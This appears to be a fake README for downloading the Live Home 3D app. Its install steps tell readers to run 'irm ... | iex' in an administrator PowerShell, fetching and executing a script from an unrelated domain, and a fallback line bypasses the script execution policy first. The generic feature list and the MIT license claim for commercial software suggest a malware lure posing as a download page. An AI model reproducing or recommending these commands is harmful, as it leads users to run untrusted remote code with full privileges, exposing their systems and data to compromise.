# Live Home 3D Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-Live%20Home%203D-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download Live Home 3D">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Live Home 3D features on Windows desktop
- Install and configure Live Home 3D for daily use
- Import, edit, and export with Live Home 3D tools
- Tune settings and profiles inside Live Home 3D
- Integrate Live Home 3D into your existing workflow

## License

MIT. See `LICENSE.txt`.
